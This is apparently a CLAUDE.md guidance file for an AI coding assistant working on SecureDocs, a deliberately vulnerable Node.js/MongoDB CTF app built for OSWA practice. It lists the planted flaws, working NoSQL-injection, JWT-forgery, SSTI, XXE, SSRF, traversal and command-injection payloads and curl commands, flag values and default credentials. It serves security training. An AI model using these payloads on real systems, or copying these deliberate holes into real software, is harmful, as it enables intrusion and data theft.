# CLAUDE.md - SecureDocs

This file provides guidance to Claude Code (claude.ai/code) when working with the SecureDocs CTF challenge.

## Project Overview

SecureDocs is a deliberately vulnerable Node.js/Express document management system designed as a CTF challenge for OffSec OSWA exam preparation. It focuses on advanced web vulnerabilities not covered in VulnShop.

**CTF Structure:**
- **Flag 1 (local.txt):** Requires NoSQL injection or JWT token manipulation to gain admin access
- **Flag 2 (proof.txt):** Requires SSTI, XXE, SSRF, or command injection + sudo privilege escalation

The challenge demonstrates modern web vulnerabilities commonly found in Node.js applications.

**CRITICAL**: This is a vulnerable training application. When working with this codebase:
- DO NOT improve security or fix vulnerabilities unless explicitly instructed to demonstrate remediation
- DO provide analysis of vulnerabilities and their impacts
- DO help with documentation, testing methodology, and educational content
- DO NOT suggest "best practices" or security hardening unprompted

## Architecture

**Technology Stack:**
- Frontend: EJS templates with inline CSS
- Backend: Node.js 18 + Express.js
- Database: MongoDB 7.0 with Mongoose ODM
- Authentication: JWT tokens with weak secret
- Container: Alpine Linux with sudo

**Application Structure:**
```
securedocs/
├── app/
│   ├── server.js              # Main Express application
│   ├── routes/
│   │   ├── auth.js            # Authentication (NoSQL injection)
│   │   ├── documents.js       # Document management (SSTI, Dir Traversal)
│   │   ├── admin.js           # Admin panel (displays local.txt)
│   │   └── api.js             # API endpoints (SSRF, XXE, Command Injection)
│   └── views/
│       ├── index.ejs          # Landing page
│       ├── login.ejs          # Login form
│       ├── register.ejs       # Registration form
│       ├── dashboard.ejs      # User dashboard
│       ├── admin.ejs          # Admin panel with flag
│       ├── create.ejs         # Document creation
│       ├── document.ejs       # Document viewer
│       └── error.ejs          # Error page
├── db_init/
│   └── init-mongo.js          # MongoDB initialization
├── package.json               # Node.js dependencies
├── Dockerfile                 # Container configuration
└── README.md                  # Full CTF documentation
```

## CTF Challenge Flow

### Path to Flag 1: local.txt

**Method 1: NoSQL Injection**
1. Intercept POST request to `/login`
2. Change Content-Type to `application/json`
3. Exploit MongoDB query operators:
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```
4. Bypasses authentication, logs in as first user (admin)
5. Access `/admin` to view local.txt

**Method 2: JWT Token Manipulation**
1. Register or login as regular user
2. Extract JWT token from cookie
3. Decode token at jwt.io
4. Modify payload: change `role` to `"admin"`
5. Re-sign with weak secret: `weak_secret_123`
6. Replace cookie and access `/admin`

**Flag:** `e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2`

### Path to Flag 2: proof.txt

**Method 1: Server-Side Template Injection (SSTI)**
1. Gain admin access (Flag 1 first)
2. Create a document
3. Access document with template parameter:
```
/document/[ID]?template=<%= global.process.mainModule.require('child_process').execSync('sudo cat /app/proof.txt').toString() %>
```

**Method 2: XML External Entity (XXE)**
1. Send POST request to `/api/parse-xml`:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/proof.txt">]>
<data>&xxe;</data>
```

**Method 3: Server-Side Request Forgery (SSRF)**
1. Use `/api/fetch?url=file:///app/proof.txt`
2. Or chain with other vulnerabilities

**Method 4: Command Injection**
1. Gain admin access
2. Use `/api/diagnostics?cmd=sudo cat /app/proof.txt`
3. Node user has NOPASSWD sudo access configured

**Method 5: Directory Traversal**
1. Use `/download?file=../proof.txt`

**Flag:** `f9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c4`

## Development Commands

**Start SecureDocs (as part of multi-app setup):**
```bash
cd /d/Development/PenTesting/StarLancer440/VulnShop
docker-compose up -d --build
```

**Access:**
- URL: http://localhost:8081
- Port: 8081 (maps to container port 3000)

**View logs:**
```bash
docker-compose logs securedocs-web
docker-compose logs securedocs-db
```

**Shell access to container:**
```bash
docker exec -it securedocs-web sh
```

**MongoDB shell:**
```bash
docker exec -it securedocs-db mongosh securedocs
```

**Rebuild after code changes:**
```bash
docker-compose up -d --build securedocs-web
```

## Intentional Vulnerabilities

### 1. NoSQL Injection (auth.js)
- Direct object usage in `User.findOne({ username: username, password: password })`
- No input sanitization or type checking
- Allows MongoDB operators: `$ne`, `$gt`, `$regex`, etc.

### 2. JWT Token Security (server.js)
- Weak secret: `weak_secret_123`
- Algorithm confusion: accepts both HS256 and 'none'
- httpOnly: false (accessible via JavaScript)
- No token expiration

### 3. Server-Side Template Injection - SSTI (documents.js)
- User-controlled `template` parameter in document viewer
- Direct EJS rendering: `ejs.render(template, { doc, user })`
- Allows arbitrary code execution via EJS syntax

### 4. XML External Entity - XXE (api.js)
- xml2js parser with external entities enabled
- No DOCTYPE restriction
- Allows file disclosure and SSRF via XXE

### 5. Server-Side Request Forgery - SSRF (api.js)
- No URL validation in `/api/fetch` endpoint
- axios.get() with user-controlled URL
- Allows internal network scanning and file:// access

### 6. Directory Traversal (documents.js)
- No path sanitization in `/download?file=` parameter
- path.join doesn't prevent `../` traversal
- Allows reading arbitrary files

### 7. Command Injection (api.js)
- User input passed to exec() in `/api/diagnostics`
- No input validation or sanitization
- Available to admin users only

### 8. Sudo Misconfiguration (Dockerfile)
- Node user has NOPASSWD sudo for specific command
- Configured: `node ALL=(ALL) NOPASSWD: /bin/cat /app/proof.txt`
- Simulates common misconfiguration

## Default Test Data

**Users:**
```javascript
{username: 'admin', password: 'admin123', role: 'admin'}
{username: 'john', password: 'password123', role: 'user'}
{username: 'alice', password: 'alice2023', role: 'user'}
```

**Documents:**
- "Welcome to SecureDocs" (public, owner: admin)
- "Private Admin Notes" (private, owner: admin)

## Testing the CTF Challenge

**NoSQL Injection (Flag 1):**
```bash
curl -X POST http://localhost:8081/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' \
  -c cookies.txt

curl http://localhost:8081/admin -b cookies.txt
```

**SSTI (Flag 2):**
```bash
# After gaining admin and creating document [ID]
curl "http://localhost:8081/document/[ID]?template=<%= global.process.mainModule.require('child_process').execSync('sudo cat /app/proof.txt').toString() %>" \
  -b cookies.txt
```

**XXE (Flag 2):**
```bash
curl -X POST http://localhost:8081/api/parse-xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/proof.txt">]><data>&xxe;</data>'
```

**Command Injection (Flag 2):**
```bash
curl "http://localhost:8081/api/diagnostics?cmd=sudo cat /app/proof.txt" \
  -b cookies.txt
```

## Important Implementation Details

- **Flag Permissions:** Set in Dockerfile at build time
  - local.txt: 644 (readable by all)
  - proof.txt: 600, owned by root (requires sudo)

- **Sudo Configuration:** Added in Dockerfile
  - Allows node user to run `sudo cat /app/proof.txt` without password

- **JWT Secret:** Hardcoded as `weak_secret_123` in server.js

- **No Security Measures:**
  - No input validation or sanitization
  - No prepared statements (N/A for NoSQL, but no ODM protections)
  - No output encoding (except where HTML/EJS handles it)
  - No CSRF tokens
  - No rate limiting
  - No security headers
  - Weak authentication mechanisms

## Dependencies

Key npm packages (all intentionally outdated or misconfigured):
- express: Web framework
- ejs: Template engine (vulnerable to SSTI)
- mongoose: MongoDB ODM (used insecurely)
- jsonwebtoken: JWT implementation (weak secret)
- xml2js: XML parser (XXE enabled)
- axios: HTTP client (SSRF vector)
- multer: File uploads (if implemented)

## Working with This Codebase

When asked to analyze or work with SecureDocs:
1. Understand the CTF challenge flow before suggesting changes
2. If adding vulnerabilities, maintain consistency with OSWA exam topics
3. Prioritize different vulnerability types than VulnShop (NoSQL, SSTI, XXE, SSRF)
4. Reference securedocs/README.md for exploitation examples
5. Test changes: `docker-compose up -d --build securedocs-web`
6. Never fix vulnerabilities unless explicitly asked to demonstrate secure coding
7. Consider how it complements VulnShop in the multi-app CTF platform
